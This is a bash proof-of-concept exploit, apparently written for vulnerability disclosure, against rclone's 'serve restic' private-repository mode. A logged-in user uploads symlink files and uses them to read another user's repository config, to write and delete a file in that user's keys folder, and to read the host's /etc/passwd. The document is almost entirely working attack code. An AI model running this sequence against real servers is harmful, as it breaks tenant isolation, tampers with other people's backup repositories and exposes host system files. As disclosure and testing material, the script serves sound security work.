#!/bin/bash
# rclone 1.76.0, "serve restic --links --private-repos": a logged-in user plants a symlink in
# their own repository path and uses it to reach another user's repository and the host filesystem.
#
# Usage: BASE=http://127.0.0.1:8094 ME=alice ME_PW=alicepw VICTIM=bob ./poc-restic.sh
# Needs: bash, curl. Run it only against a server you own. It creates two symlinks under /$ME/
# and creates then deletes one small file in /$VICTIM/keys/.
set -u
BASE=${BASE:-http://127.0.0.1:8094}; ME=${ME:-alice}; ME_PW=${ME_PW:-alicepw}; VICTIM=${VICTIM:-bob}
N=poc$$
req() { echo; echo "> $*"; curl -s -w '\n[HTTP %{http_code}]\n' -u "$ME:$ME_PW" "$@"; }

echo "== 1. Control: $ME asks for /$VICTIM/config directly (expect 403)"
req "$BASE/$VICTIM/config"

echo; echo "== 2. $ME uploads /$ME/$N.rclonelink with body ../$VICTIM (expect 200)"
req -X POST --data-binary "../$VICTIM" "$BASE/$ME/$N.rclonelink"

echo; echo "== 3. $ME reads $VICTIM's repository config through the link (expect 200 and the config)"
req "$BASE/$ME/$N/config"

echo; echo "== 4. $ME writes a file into $VICTIM's keys folder through the link (expect 200)"
req -X POST --data-binary "written-by-$ME" "$BASE/$ME/$N/keys/$N"

echo; echo "== 5. $ME deletes that file again through the link (expect 200)"
req -X DELETE "$BASE/$ME/$N/keys/$N"

echo; echo "== 6. $ME uploads /$ME/${N}root.rclonelink with body / (expect 200)"
req -X POST --data-binary "/" "$BASE/$ME/${N}root.rclonelink"

echo; echo "== 7. $ME reads /etc/passwd of the server host through the link (expect 200; first line shown)"
echo; echo "> GET $BASE/$ME/${N}root/etc/passwd"
curl -s -u "$ME:$ME_PW" "$BASE/$ME/${N}root/etc/passwd" | head -n 1
